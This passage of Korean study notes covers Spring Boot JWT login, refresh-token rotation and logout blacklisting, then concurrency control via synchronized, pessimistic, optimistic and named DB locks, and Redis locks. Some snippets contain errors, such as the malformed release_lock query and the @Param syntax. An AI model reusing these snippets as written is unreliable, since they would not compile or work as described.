        T body,
        String refreshToken
) {}

// LoginResponse
@Builder
public record LoginResponse(

        AtInfo atInfo,
        MemberInfo memberInfo
){

    public static LoginResponse of(AtInfo atInfo, MemberInfo memberInfo){
        return LoginResponse.builder()
                .atInfo(atInfo)
                .memberInfo(memberInfo).build();
    }

    @Builder
    public record AtInfo(
            String accessToken,
            String tokenType,
            Long expiresIn
    ){
        public static AtInfo of(String accessToken, String tokenType, Long expiresIn){
            return AtInfo.builder()
                    .accessToken(accessToken)
                    .tokenType(tokenType)
                    .expiresIn(expiresIn).build();
        }
    }

    @Builder
    public record MemberInfo(
            Long memberId,
            String name,
            String email
    ){
        public static MemberInfo from(Member member){
            return MemberInfo.builder()
                    .memberId(member.getId())
                    .name(member.getName())
                    .email(member.getEmail())
                    .build();
        }
    }
}

// AuthService
/***
 * 함수 기능: 로그인을 수행한다. 성공 시, AT(Response Body)와 RT(Cookie)가 반환된다.
 * @param request 로그인 요청 (이메일, pw)
 * @return TokenIssueResult AtInfo, MemberInfo, RT
 */
public TokenIssueResult<LoginResponse> login(LoginRequest request) {

    try {
        UsernamePasswordAuthenticationToken unauthenticatedToken = UsernamePasswordAuthenticationToken.unauthenticated(request.email(), request.password());

        Authentication authentication = authenticationManager.authenticate(unauthenticatedToken);
        CustomUserDetails principal = (CustomUserDetails) authentication.getPrincipal();

        // 인증 후, JwtUtil을 통해 AT, RT 발급
        String AT = jwtUtil.createAT(principal.getMemberId(), principal.getRole());
        String RT = jwtUtil.createRT(principal.getMemberId());

        // 발급된 RT는 Redis에 저장
        refreshTokenRepository.save(principal.getMemberId(), RT, Duration.ofSeconds(jwtUtil.getRtValiditySeconds()));

        // AT는 응답 형식에 맞춰 반환, RT는 컨트롤러에서 쿠키에 담아 응답함.
        LoginResponse.AtInfo atInfo = LoginResponse.AtInfo.of(AT, "AT", jwtUtil.getAtValiditySeconds());

        // 인증객체를 통해 회원 조회
        Member member = memberRepository.findById(principal.getMemberId())
                .orElseThrow(() -> new MemberException(MemberErrorCode.MEMBER_NOT_FOUND));
        LoginResponse.MemberInfo memberInfo = LoginResponse.MemberInfo.from(member);

        return new TokenIssueResult<>(LoginResponse.of(atInfo, memberInfo), RT);
    } catch (BadCredentialsException e){
        throw new AuthException(AuthErrorCode.INVALID_CREDENTIALS);
    } catch (AuthenticationException e){
        log.warn("[로그인 실패] {}", e.getMessage());
        throw new AuthException(AuthErrorCode.AUTHENTICATION_FAILED);
    }
}

// CookieUtil
@Component
public class CookieUtil {

    @Value("${jwt.rt-validity}") private long rtValidityMillis;

    /***
     * 함수 기능: RT를 담은 쿠키를 응답 헤더에 추가한다.
     * @param response 쿠키를 실을 응답 객체
     * @param refreshToken 쿠키에 담을 RT 원문
     */
    public void setRtCookie(HttpServletResponse response, String refreshToken){

        ResponseCookie cookie = ResponseCookie.from("refreshToken", refreshToken)
                .httpOnly(true)
                .secure(false)
                .sameSite("Lax")
                .path("/api/auth/reissue")
                .maxAge(Duration.ofMillis(rtValidityMillis))
                .build();

        response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
    }
}

// AuthController
@SecurityRequirements
@Operation(summary = "로그인", description = "로그인을 진행합니다.")
@PostMapping("/login")
public ApiResponse<LoginResponse> login(
        @Valid @RequestBody LoginRequest request,
        HttpServletResponse response
        ){

    TokenIssueResult<LoginResponse> result = authService.login(request);
    cookieUtil.setRtCookie(response, result.refreshToken());

    return ApiResponse.onSuccess(AuthSuccessCode.LOGIN_OK, result.body());
}
```

### 6. /api/auth/reissue를 통해 AT, RT 재발급받기

```java
/*** RefreshTokenRepo
 * 함수 기능: 제시된 RT가 저장된 값과 일치하는지 대조한다.
 * @param memberId 회원 식별자
 * @param refreshToken 대조할 RT 원문
 * @return 일치 여부를 구분한 상태값 (NOT_FOUND, VALID, MISMATCH)
 */
public RefreshTokenStatus verify(Long memberId, String refreshToken){

    String hashedRt = redisTemplate.opsForValue().get("rt:" + memberId);

    if (hashedRt == null){
        return RefreshTokenStatus.NOT_FOUND;
    }

    return hashedRt.equals(hash(refreshToken)) ? RefreshTokenStatus.VALID : RefreshTokenStatus.MISMATCH;
}

/***
 * 함수 기능: 해당 회원의 RT를 삭제한다. 재사용 감지와 로그아웃에서 사용.
 * @param memberId 회원 식별자
 */
public void delete(Long memberId){
    redisTemplate.delete("rt:" + memberId);
}

/*** AuthService
 * 함수 기능: RT를 검증하고 AT와 RT를 재발급한다. 사용된 RT는 폐기된다. (RTR)
 * @param refreshToken 쿠키로 전달된 RT 원문
 * @return 새 AT를 담은 응답 바디와 쿠키로 내려보낼 새 RT
 */
public TokenIssueResult<ReissueResponse> reissue(String refreshToken) {

    // refreshToken 쿠키가 오지 않은 경우
    if (!StringUtils.hasText(refreshToken)){
        throw new AuthException(AuthErrorCode.RT_COOKIE_MISSING);
    }

    // 제시된 RT 검증
    Claims claims = jwtUtil.parseRT(refreshToken);
    Long memberId = Long.parseLong(claims.getSubject());

    // Redis에 담긴 RT와 제시된 RT를 비교 후 분기
    // NOT_FOUND = 로그아웃 혹은 무효화된 세션 -> 재로그인 유도
    // MISMATCH = 재사용 감지 -> RT 폐기 후 재로그인 유도
    // VALID = 정상 로직
    RefreshTokenStatus status = refreshTokenRepository.verify(memberId, refreshToken);

    if (status == RefreshTokenStatus.NOT_FOUND){
        throw new AuthException(AuthErrorCode.RT_NOT_FOUND);
    } else if (status == RefreshTokenStatus.MISMATCH){
        log.warn("[RT 재사용 감지] memberId={}", memberId);
        refreshTokenRepository.delete(memberId);
        throw new AuthException(AuthErrorCode.RT_REUSE_DETECTED);
    }

    // 새 토큰 발급 후, RT는 Redis에 저장
    Member member = memberRepository.findById(memberId)
            .orElseThrow(() -> new MemberException(MemberErrorCode.MEMBER_NOT_FOUND));

    String newAt = jwtUtil.createAT(memberId, member.getRole());
    String newRt = jwtUtil.createRT(memberId);

    refreshTokenRepository.save(memberId, newRt, Duration.ofSeconds(jwtUtil.getRtValiditySeconds()));

    // 응답 생성
    LoginResponse.AtInfo atInfo = LoginResponse.AtInfo.of(newAt, TokenType.AT, jwtUtil.getAtValiditySeconds());
    return new TokenIssueResult<>(new ReissueResponse(atInfo), newRt);
}
```

- `JwtAuthenticationFilter`에서 `parseRT()`를 수행하면 안되고, `AuthService`에서 수행한다.

  `/reissue`는 인증을 요구하지 않는다. 만약, 잘못된 RT(서명 오류, 타입 불일치 등)를 제시하여도 `attribute`에는 기록되지만 `doFilter`에 의해 체인이 계속되고 결국 컨트롤러까지 도달하게 된다.
  또한 전역 필터에 단일 엔드포인트 전용 로직이 들어가면 안된다. `JwtFilter`는 `OncePerRequestFilter`라 모든 요청에 실행된다. RT 검증이 필요한 곳은 `/reissue`하나뿐이다. 그리고 재발급은 “인증”이 아니라 “토큰 교환”이다.


### 7. 로그아웃 시, AT를 블랙리스트에 추가하고 RT를 폐기하기

```java
/*** TokenBlacklistRepo
 * 함수 기능: AT의 jti를 블랙리스트에 등록한다.
 * @param jti 차단할 AT의 jti 클레임
 * @param ttl AT의 잔여 수명
 * @param reason 차단 사유
 */
public void blacklist(String jti, Duration ttl, String reason){

    // 이미 만료된 AT는 저장 x
    if (ttl.isZero() || ttl.isNegative()){
        return;
    }
    redisTemplate.opsForValue().set(
            "bl:" + jti, reason, ttl
    );
}

/***
 * 함수 기능: 해당 jti가 블랙리스트에 등록되어있는지 확인한다.
 * @param jti 확인할 AT의 jti 클레임
 * @return 등록되어 있으면 true
 */
public boolean isBlacklisted(String jti){

    try {
        return Boolean.TRUE.equals(redisTemplate.hasKey("bl:" + jti));
    } catch (DataAccessException e){
        log.error("[블랙리스트 조회 실패] Redis 장애로 검사를 생략합니다.", e);
        return false;
    }
}

/*** AuthService
 * 함수 기능: 로그아웃을 수행한다. RT를 폐기해 재발급을 막고, 현재 AT를 bl에 등록해 무효화한다.
 * @param memberId 회원 식별자
 * @param bearerToken Authorization 헤더 원문 ("Bearer {AT}")
 */
public void logout(Long memberId, String bearerToken){

    // RT를 제거하여 재발급 경로를 먼저 끊는다.
    refreshTokenRepository.delete(memberId);

    // AT를 파싱한다.
    Claims claims = jwtUtil.parseAT(bearerToken.substring(7));

    // AT를 블랙리스트에 추가한다.
    tokenBlacklistRepository.blacklist(
            claims.getId(),
            Duration.ofMillis(jwtUtil.getRemainingMillis(claims)),
            "logout");

    log.info("[로그아웃] memberId={}", memberId);
}

// AuthController
@Operation(summary = "로그아웃", description = "로그아웃을 진행합니다.")
@PostMapping("/logout")
public ApiResponse<Void> logout(
        @AuthenticationPrincipal CustomUserDetails userDetails,
        @RequestHeader(HttpHeaders.AUTHORIZATION) String bearerToken,
        HttpServletResponse response
        ){
    authService.logout(userDetails.getMemberId(), bearerToken);
    cookieUtil.expireRtCookie(response);

    return ApiResponse.onSuccess(AuthSuccessCode.LOGOUT_OK);
}
```

### 8. API 요청 시, AT가 블랙리스트 목록인가 확인하는 과정 추가하기

```java
// JwtAuth..Filter
// 파싱한 토큰을 검증하고 payload를 추출하여 인증객체를 생성한다.
private Authentication getAuthentication(String token) {

    Claims claims = jwtUtil.parseAT(token);

    // 블랙리스트에 등록된 AT의 경우, 서명이 유효해도 거부한다.
    if (tokenBlacklistRepository.isBlacklisted(claims.getId())){
        log.warn("[블랙리스트 토큰 사용] jti={}", claims.getId());
        throw new AuthException(AuthErrorCode.BLACKLISTED_TOKEN);
    }

    CustomUserDetails userDetails = new CustomUserDetails(
            Long.valueOf(claims.getSubject()),
            Role.valueOf(claims.get("role", String.class)),
            null);

    return UsernamePasswordAuthenticationToken.authenticated(
            userDetails, null, userDetails.getAuthorities());
}
```
</div>
</details>

## 4주차 동시성 제어

<details>
<summary>동시성 개념 이해하기</summary>

## 동시성

### 동시성이란? (Concurrency)

**여러 작업의 실행이 시간적으로 겹쳐 진행되는 성질 →** 여러 작업이 `공유 상태에 접근`하고, 그 중 `하나 이상이 상태를 변경`할 때 `실행 순서에 따라 의도치 않는 결과`가 발생할 수 있다.

이를 방지하고 데이터의 일관성을 유지하기 위해 동시성 제어가 필요하다.

### 동시성 관련 발생 문제

1. **Race Condition** (경쟁 조건)

   여러 작업이 공유 상태에 접근할 때, 실행 순서나 타이밍에 따라 의도하지 않은 결과가 발생하는 상황

    ```java
    stock = 1
    
    스레드A: stock 읽음(1)
    스레드B: stock 읽음(1)
    
    [CASE 1]
    스레드A: stock - 1 = 0 저장
    스레드B: stock + 1 = 2 저장
    
    최종: stock = 2  ----------------------------------
                                                      |
    [CASE 2]                                          |
    스레드B: stock + 1 = 2 저장               스레드 실행 순서에 
    스레드A: stock - 1 = 0 저장                 따라 결과가 다름
                                                      |
    최종 : stock = 0  ---------------------------------
    ```

2. **Deadlock** (교착 상태)

   두 스레드가 서로 상대방의 락을 기다리며 영원히 멈춤

    ```java
    스레드A: 락1 획득 -> 락2 대기
    스레드B: 락2 획득 -> 락1 대기
    -> 무한 대기 발생
    ```

3. **Starvation**

   특정 스레드가 계속 락을 얻지 못하여 실행하지 못하는 경우

    ```java
    스레드A: 락1 획득 대기 중
    다른 스레드들: 락1을 계속 가져감
    스레드A: 락1을 쥘 때까지 영원히 대기
    ```


### 동시성 제어 방법

1. **Mutex**

   한 번에 한 스레드만 임계 구역에 들어가게 하는 자물쇠. 열쇠가 하나뿐이고, **`잠근 사람만 열 수 있다.`**

    ```java
    mutex = Mutex()
    seatCount = 10
    
    function reserve():
    	mutex.lock() // 이미 잠겨 있으면 대기
    	try:
    		if (seatCount > 0):
    			seatCount -= 1
    	finally:
    		mutex.unlock() // 반드시 해제
    ```

2. **Semaphore**

   `카운터`를 들고 “동시에 N개까지 허용”하는 장치이다.

    ```java
    semaphore = Semaphore(3) // 동시 3개까지
    
    function callExternalApi():
    	semaphore.acquire() // 카운터 -1, 0이면 대기
    	try:
    		callPaymentGateway()
    	finally:
    		semaphore.release() // 카운터 +1
    ```

3. **Monitor**

   Mutex에 조건 대기를 결합한 구조. “들어가는 건 한 명씩” + “조건이 안 맞으면 자리를 비켜주고 기다린다”

    ```java
    monitor BoundedBuffer:
    	queue = []
    	notEmpty = Condition()
    	notFull = Condition()
    	
    	function put(item):
    		while queue.isFull():
    			notFull.wait() // 락을 놓고 대기
    		queue.add(item)
    		notEmpty.signal() // 기다리던 컨슈머 깨움
    		
    	function take():
    		while queue.isEmpty():
    			notEmpty.wait()
    		item = queue.remove()
    		notFull.signal() // 기다리던 제공자 깨움
    		return item
    ```

   `wait()`는 락을 반납하고 잠들었다가, `signal()`로 깨어나면 락을 다시 얻고 이어간다.

   ex) Java의 `synchronized` + `wait()`, `notify()`


## JVM & synchronized

- https://www.youtube.com/watch?v=HGCSxKkwSjM
    1. **Java는 무엇이 다를까?**

       C++ 개발자(전권을 가진 황제 + 잡다한 노동을 하는 일꾼) - 객체의 소유권을 가지며, 라이프 사이클을 관리할 책임도 가진다.

       Java 개발자(JVM이 메모리를 대신 관리해준다.) → JVM 구조를 이해해야 한다. (성능 제약의 가능성)

       !image.png

       자바 소스코드 → JVM이 이해할 수 있는 자바 바이트 코드로 변환 (확장자가 `.java -> .class`로 바뀌게 된다.

    2. **JVM이란?**

       메모리 관리를 대신 해주는 소프트웨어. + 플랫폼 제약을 느끼지 않도록 돕는 소프트웨어

       !image.png

    3. **JVM 구성 요소**

       !image.png

        1. Class Loader - 필요한 클래스를 로딩하는 역할

           개발자가 만든 클래스, 자바에서 필수적으로 필요한 라이브러리 등

        2. Runtime Data Area - 메모리를 할당받아 관리

           Heap에는 new로 생성한 인스턴스가 담긴다. Method Area에는 문자열 상수나 클래스에 대한 메타 정보가 담긴다.

        3. Execution Engine - 메모리에 로딩된 코드를 실행

           Garbage Collector가 Heap에 있는 필요 없는 인스턴스들을 삭제하여 메모리를 관리한다.

           Interpreter & JIT complier- JVM이 플랫폼 제약을 느끼지 않도록 하게 해주는 역할을 한다. 4와 연결

    4. **Java는 어떻게 컴파일 될까?**

       !image.png

       자바는 하이브리드 언어 (컴파일러, 인터프리터 방식 둘 다 사용한다.)

       자바 코드 → 자바 바이트 코드의 변환은 `javac`라는 컴파일러가 진행한다. 자바 바이트 코드 → 기계어의 변환은 `인터프리터와 JIT 컴파일러`가 진행한다. (JIT=Just In Time)

       JIT 작동 방식

       !image.png

        1. 먼저, `javac`가 소스코드를 바이트 코드로 바꾼다.
        2. 바이트 코드가 JVM에 넘어가게 되면 클래스 로더가 이를 받아서 메서드 캐시라는 공간에 저장을 하게 된다.
        3. 기본적으로 메서드 캐시에 저장된 메서드는 “항상 인터프리터가 실행을 한다” 이게 디폴트이다. (이때, 인터프리터는 코드가 몇 번이나 사용되는지 카운터를 하게 된다.)
        4. 반복되는 코드가 감지가 되면, JIT 컴파일러가 메서드 캐시 안에 있는 코드를 받아와서 최적화와 컴파일을 진행하여 코드 캐시라는 곳에 저장을 한다.
        5. 그리고 나서 또 똑같은 코드가 반복이 된다면, 인터프리터는 메서트 캐시가 아니라 코드 캐시에 미리 최적화와 컴파일을 해놓은 코드를 그대로 실행한다.
- https://www.youtube.com/watch?v=UzaGOXKVhwU
    1. JVM?

       크로스 컴파일: 타켓 플랫폼에 맞춰 컴파일하는 것. (C/C++은 이렇게 플랫폼 불일치 문제를 해결했다.)

       !image.png

       JVM은 근본적으로 문제를 해결했다. 자바 바이트 코드는 JVM이 설치된 플랫폼이라면 어디서든 실행이 된다.

       !jvm_compiler_pipeline (1).png.png)

        ```java
        1. 컴파일 (javac)
        	- .java를 .class(자바 바이트 코드)로 변환
        	- 특정 CPU용이 아니라 JVM이 이해하는 중간 코드 형태
        	
        2. 로딩/링킹 (클래스 로더)
        	 - .class를 JVM 메모리(런타임 데이터 영역)에 올림
        	 
        3. 인터프리터 실행
        	- JVM 인터프리터가 자바 바이트 코드를 명령어 단위로 읽어 해석하며 실행
        	- 이때, JVM에 준비되어 있던 machine code를 사용함
        	
        4. JIT 컴파일
        	- 자주 실행되는 코드는 JIT 컴파일러가 실행 중에 최적화 코드로 바꿔 재사용
        ```

    2. JVM 내부 구조

       !JVM의 전체 구조

       JVM의 전체 구조

       !JVM Runtime Data Area의 내부 구조 (힙과 메서드 영역은 스레드가 서로 공유한다는 것을 알 수 있다.)

       JVM Runtime Data Area의 내부 구조 (힙과 메서드 영역은 스레드가 서로 공유한다는 것을 알 수 있다.)

       MethodArea: 클래스 로더가 클래스 파일을 읽어오면, 클래스 정보를 파싱해서 Method Area에 저장. 클래수 수준의 정보(클래스 이름, 부모 클래스 이름, 메소드, 변수)를 저장 (스레드끼리 서로 공유)

       Heap: 프로그램을 실행하면서 생성한 모든 객체 인스턴스를 저장 (스레드끼리 서로 공유)

       Stack: 자바 스택은 스레드 별로 1개만 존재하고, 스택 프레임은 메서드가 호출될 때마다 생성된다. 메서드 실행이 끝나면 스택 프레임은 pop되어 스택에서 제거된다. (스레드마다 하나씩 존재)

       Program Counter: 스레드 내 현재 실행할 스택 프레임을 가리키는 포인터

       네이티브 메소드 스택: C, C++로 구현되어 있는 라이브러리를 사용하는 경우 JNI를 통해 Native Method Library를 사용한다.


### Spring Boot는 프로세스인가?

Spring Boot 애플리케이션 = 하나의 JVM 프로세스이다.

→ 빈들은 Heap((스레드 간 공유 영역)에 생성되고 `ApplicationContext`가 참조를 관리한다.

→ 동시에 여러 사용자 요청을 처리하게 위해 멀티스레드 도입

→ 각 스레드는 Heap에 있는 같은 `Bean`들을 공유하며 요청을 처리한다.

### Spring과 동시성

스프링은 다음 세 가지 이유로 동시성 문제가 발생할 수 있다.
1. 여러 스레드가 동시에 실행 (Thread per Request + 동시 요청)
2. 공유되는 상태 (`mutuable state`)가 존재 → 힙 영역에 있는 객체 인스턴스, 배열 등
3. 그 상태를 읽고 쓰는 과정이 원자적이지 않음

### JVM 프로세스 (스프링 부트 서버가 여러 개가 되는 경우)

```java
EC2 #1 → JVM 프로세스 (힙 A)
EC2 #2 → JVM 프로세스 (힙 B)   ← 서로 메모리(힙 영역)를 전혀 공유하지 않음
          ↓
       같은 MySQL
```

## 동시성 해결 방법

### 1. Synchronized

**Synchronized 키워드의 동작 방식과 모니터 락 (**https://mangkyu.tistory.com/458)

자바 컴파일러(`javac`)가 `synchronized` 키워드를 컴파일하면 `moniterenter`와 `monitorexit`라는 두 가지 바이트코드 명령어가 각각 동기화 블록 전후에 생성된다.

이때, 두 명령어 모두 락으로 사용할 객체를 참조 타입 매개 변수로 받는데, 이것이 가능한 이유는 모든 객체가 내부에 자신의 락을 가지고 있기 때문이다. 이를 `모니터 락`이라고 부르며, 내부적으로는 Mutex로 동작한다.

스레드가 synchronized 블록에 진입하면 해당 객체의 모니터 락을 획득하고, 블록을 벗어날 때 락을 해제하게 된다. 스레드가 객체의 모니터 락을 획득하려고 시도할 때, 이미 다른 스레드가 해당 락을 보유하고 있다면, 현재 스레드는 락이 해제될 때까지 대기 상태에 들어간다.

이때 해당 스레드의 상태는 `RUNNABLE` 상태에서 `BLOCKED` 상태로 전환되고, 락을 획득할 때까지 무한정 대기한다.

!BankAccount 객체에 대해 2개의 스레드가 동시에 인출을 시도하는 상황

BankAccount 객체에 대해 2개의 스레드가 동시에 인출을 시도하는 상황

1. 스레드 t1은 해당 객체의 모니터 락을 획득했기 때문에 withdraw() 메서드에 진입한다.
2. 스레드 t2도 withdraw() 메서드 호출을 시도한다.
3. 하지만, 해당 객체의 락은 t1이 점유하고 있다. 그래서 BLOCKED 상태로 대기한다.
4. t2 스레드는 BankAccount 객체의 락을 획득하기 위해 무한정 대기한다.

**synchronized의 한계**

- 각 스레드마다 DB에서 새로 읽어와서 별도의 객체를 힙 영역에 올리고 DB에 저장한다면?
  → synchronized로 A 객체의 락을 획득했지만, 다른 스레드는 다른 새로운 A 객체의 락을 가지고 DB에 반영하게 된다.
- 공정성 문제: 락의 획득 순서가 보장되지 않음
- 무한 대기 문제: 대기하는 스레드를 깨우는 등의 제어 불가

그래서 객체에 락을 거는 것은 서로 다른 객체 인스터스를 사용하게 되는 관계(영속성 컨텍스트는 스레드마다 별개)로 무의미하기에 객체에 접근하는 Service 코드 내 함수에 락을 걸 수 있다. → 싱글톤으로 관리하기 때문에 애플리케이션 전체에서 서비스 빈 인스턴스는 단 하나만 존재한다.

→ 이렇게 하면 동시성을 성공적으로 제어했다고 할 수 있을까? `불가능하다`

**이유1. 트랜잭션 경계가 락 바깥에 있다.**

`@Transactional`은 AOP 프록시가 처리하므로, 커밋이 메서드 바깥에서 일어난다.

```java
@Service
public class OrderService {

    @Transactional
    public synchronized void createOrder(Long itemId) {   // ← 락은 이 메서드 안에서만
        Item item = itemRepository.findById(itemId).orElseThrow();
        item.decreaseStock(1);
    }
}

// 프록시가 실행하는 코드
public void createOrder(Long itemId){
	TransactionStatus tx = txManager.getTransaction(...); // 1. 트랙잭션 시작
	try {
		target.createOrder(itemId); // 2. 락 얻고 걸어 잠금
		// createOrder 메서드 종료 = 락 해제 (커밋은 아직 안함)
		txManager.commit(tx); // 3. 이제서야 flush + 커밋
	} catch (Exception e){
		txManager.rollback(tx);
		throw e;
	}
}
```

- 2와 3 사이 단계에서 락은 풀렸다. 그런데 DB에는 반영되지 않았다. 이 틈에 B가 들어와 조회한다면? → 동시성 문제 발생

그래서 고치려면 순서를 뒤집어야 한다. (락이 트랜잭션을 감싸도록)

```java
@Service
@RequiredArgsConstructor
public class OrderFacade {

    private final OrderService orderService;   // @Transactional을 가진 별도 빈

    public void createOrder(Long itemId, Long memberId) {
        synchronized (this) {
            orderService.createOrder(itemId, memberId);   // 시작~커밋이 모두 락 안에서
        }
    }
}
```

- 같은 클래스 안에서 `this.createOrder()`로 부르면 프록시를 거치지 않아 락이 트랜잭션 전체를 감싸게 된다.

**이유2. 서버가 여러 대면 무력한다. (위 해결 방법을 써도)**

싱글톤은 ApplicationContext 하나당 하나를 유지하는 것이다. 서버가 2대면 AC도 2개고, 서비스 인스턴스도 2개이다. 서로의 존재를 전혀 모르게 되어 락을 걸어도 의미가 없어진다.

### 2. DB 락 (낙관, 비관, 네임드 락)

#### **2-1. 비관적 락 (Pessimistic Lock)**

“데이터 충돌이 무조건 발생할 것이다”라고 비관적으로 가정하고, 아예 처음부터 DB 단에서 자물쇠를 걸어버리는 방식

- 동작 원리: 트랜잭션이 시작될 때 데이터에 락을 건다. 다른 사용자는 이 락이 풀릴 때까지 해당 데이터를 읽거나 수정할 수 없고 대기해야 한다.
- 장점: 동시성 문제를 완벽하고 확실하게 방어한다.
- 단점: 다른 요청들이 줄을 서서 대기해야 하므로 응답속도가 저하된다. 또한, 서로가 서로의 락이 풀리기를 기다리는 데드락에 빠질 위험 존재.

```java
public interface RoomRepository extends JpaRepository<Room, Long> {
	// 쿼리가 실행될 때, DB 레벨에서 배타적 락을 건다.
	@Lock(LockModeType.PESSIMISTIC_WRITE)
	@Query("SELECT r FROM Room r WHERE r.id = :id")
	Optional<Room> findByIdWithPessimisticLock(@Param("id" Long id));
}
```

**PESSIMISTIC_WRITE vs PESSIMISTIC_READ**

|  | PESSIMISTIC_READ | PESSIMISTIC_WRITE |
| --- | --- | --- |
| 락 종류 | 공유 락 (S) | 배타 락 (X) |
| 동시 보유 | 여러 트랜잭션이 동시 접근 가능 | 단 한 트랜잭션만 접근 가능 |
| 막는 대상 | 쓰기만 | 읽기, 쓰기 모두 |
| 사용처 | 읽는 동안 바뀌면 안되는 경우 | 읽고 나서 쓸 때, 서로 충돌나게 써버리면 안되는 경우 |

`PESSIMISTIC_READ`를 쓰면 A와 B가 둘 다 S 락을 잡는다. 그리고 둘 다 해당 레코드를 `UPDATE`하려고 X 락으로 승격을 시도한다. A는 B의 S락 때문에 못 올라가고, B는 A의 S락 때문에 못 올라간다. (`데드락 발생`)

그래서 **읽고 → 값을 업데이트한다**의 패턴에는 반드시 `PESSIMISTIC_WRITE`이다.

`PESSIMISTIC_READ`는 값을 업데이트 하지 않는 경우에만 사용한다. (ex) 잔액을 읽어서 보고서를 만드는 동안 잔액이 변하면 안된다와 같은 경우)

#### **2-2. 낙관적 락 (Optimistic Lock)**

“데이터 충돌은 거의 발생하지 않을 것이다”라고 낙관적으로 가정하고, 일단 락을 걸지 않고 업데이트를 진행하는 방식. 이름은 ‘락’이지만 실제 DB 엔진의 락 기능을 쓰지 않고 애플리케이션 단에서 처리한다.

- 동작 원리: 테이블에 `version`이라는 컬럼을 추가한다. 데이터를 읽을 때 버전을 확인하고, 수정할 때 “내가 읽었던 버전이 맞는지” 확인하며 업데이트한다. 만약 그 사이 다른 사람이 수정해서 버전이 올라갔다면 업데이트 실패시킨다.
- 장점: DB에 락을 걸지 않으므로 성능 저하가 없고 빠르다. 읽기 요청이 많은 시스템에 적합하다.
- 단점: 충돌이 발생했을 때 튕겨 나간 요청에 대해 재시도 로직을 구현해야 한다.

```java
@Entity
public class Room {
	@Id @GeneratedValue
	private Long id;
	
	private int availableCount;
	
	// 이 어노테이션 하나로 JPA가 업데이트 시 자동으로 버전을 비교하고 올려준다.
	@Version
	private Long version;
}
```

#### **2-3. 네임드 락 (Named Lock)**

테이블이나 행이 아니라 사용자가 정한 문자열 이름에 거는 락이다. 실제 데이터와는 관계가 없고, DB 서버가 “이름 → 소유 커넥션” 매핑 정보를 직접 관리하여 앱 서버 A의 커넥션이 `item:2`를 갖고 있으면, 앱 서버 B의 커넥션이 같은 이름으로 `GET_LOCK`을 호출해도 대기시키는 방식이다.

```java
// 락 획득하기 (GET_LOCK)
@Query(value = "select get_lock(:key, 3)", nativeQuery = true) // 락 얻기까지 최대 3000ms 대기
void getLock(String key);

// 락 반납하기 (RELEASE_LOCK)
@Query(value = "select release_lock(:key, key)", nativeQuery = true)
void releaseLock(String key);

// 서비스 계층
public class NamedLockItemService {
	@Transactional
	public void namedLockBuy(Long id, Long quantity){
		try {
			// 네임드 락 획득
			lockRepository.getLock(id.toString());
			itemService.buyItem(id, quantity); // 락을 가졌으니 실제 객체 수량 감소 로직 수행
		} finally {
			// 네임드 락 해제 필수
			lockRepository.releaseLock(id.toString());
		}
	}
}
```

- getLock(”2”)는 상품 테이블을 조회하지 않고, 그냥 문자열 “2”를 잠근다. → 따라서 id=2 상품의 수량을 바꾸는 모든 경로가 `namedLockBuy`처럼 같은 이름으로 락을 먼저 잡도록 코드를 설계해야한다.

다른 커넥션이 같은 이름으로 `GET_LOCK`을 호출하면, 락이 풀리거나 타임아웃이 날 때까지 대기한다. → **트랜잭션이 아니라 커넥션에 묶인다.**

<aside>

💡정리

Synchronized(`애플리케이션 메모리 안의 락`)는 앱 서버가 여러 대일 때 무의미해진다. 각 서버 JVM 안에서만 유효하기 때문에. → 그래서 DB의 한 행을 잠가버리거나 (`비관적락`), 버전 값이 DB행에 저장되거나(`낙관적락`) ,MySQL 서버가 “이름 → 소유 커넥션” 정보를 관리(`네임드락`)하여 동시성 문제를 예방한다.

하지만 DB 서버가 여러 대면 DB 락도 무의미해진다. MySQL 인스턴스 하나의 메모리에만 존재하기 때문에. → Redis 분산 락 사용.

</aside>

### 3. Redis (Lettuce, Redisson)

분산 락을 구현하기 위해 Lock에 대한 정보를 Redis에 보관하고, 분산 환경의 서버는 공통된 Redis를 통해 임계 영역에 접근할 수 있는지 확인한다.

#### 3-1. Lettuce

SETNX(`Set if Not Exists`) 명령어를 활용하여 분산 락을 구현한다. SETNX는 락을 못한 스레드는 애플리케이션 코드에서 일정 간격을 재시도하는 스핀 락 방식이다.

```java
// Redis Lock 획득 & 삭제 로직
@Component
@RequiredArgsConstructor
public class RedisLettuceStructure {

	private final RedisTemplate<String, String> redisTemplate;
	
	// Redis에 key가 존재한다면 false 반환 -> 락 획득 실패
	// Redis에 key가 존재하지 않는다면 true 반환 -> 락 획득 성공
	public Boolean generateLock(Long key, int timeout){
		return redisTemplate
						.opsForValue()
						.setIfAbsent(key.toString(), "lock", Duration.ofMillis(timeout));
	}
	
	public Boolean deleteLock(Long key){
		return redisTemplate.delete(key.toString());
	}
}

// Redis Lettuce 방식
@Component
@RequiredArgsConstructor
public class RedisLettuceService {

	private final RedisLettuceStructure redisLettuceStructure;
	private final ItemService itemService;
	
	public void buyItem(Long key, Long quantity){
	
		// Spin Lock -> true가 반환될 때까지 반복, 즉 락을 획득하기 까지
		while (!redisLettuceStructure.generateLock(key, 3000)){
			Thread.sleep(100); // Redis의 부하를 줄여주기 위함
		}
		
		try {
			itemService.buyItem(key, quantity); // 락 획득 시 비즈니스 로직 수행
		} finally {
			redisLettuceStructure.deleteLock(key); // 락 해제
		}
	}
}
```

**스핀 락 방식의 문제점**

지속적으로 락의 획득을 시도하면서 Redis에 많은 부하가 생긴다. (Thread.sleep()을 통해 개선하였지만, 계속 SETNX명령어를 날리니까)

또한, 계속 락을 획득하기 위해 시도하다가 락을 가지고 있는 스레드가 비정상적으로 종료되면 무한 대기 상태로 빠질 수 있다. 그래서 락을 획득하는 최대 허용 시간을 지정해야 한다.

#### 3-2. Redisson

Redis의 Pub/Sub 방식으로 락을 구현한다.

별도의 채널을 만들고, 락을 점유 중인 스레드의 락이 해제되면 대기중인 스레드에게 알림을 주어 락 점유를 시도하는 방식이다.

```java
public class RedissonService {
	
	// Redis 기반의 Java 클라이언트 라이브러리 (분산 락, 메시징 큐, 캐시 등을 간편하게 구현할 수 있도록 지원)
	private final RedissonClient redissonClient; 
	private final ItemService itemService;
	
	public void buyItem(Long id, Long quantity){
		
		// 지정된 이름으로 RLock 객체를 생성하며, Redis의 key로 사용된다.
		RLock lock = redissonClient.getLock("lock:item:" + id); // "lock:item:1"
		
		try {
			// tryLock(long waitTime, long leaseTime, TimeUnit unit)
			// 주어진 시간 동안 락 획득을 시도하며, 성공하면 지정된 시간 후 자동으로 해제된다.
			boolean available = lock.tryLock(10, 2, TimeUnit.SECONDS);
			
			if (!available) {
				log.info("lock 획득 실패");
				return;
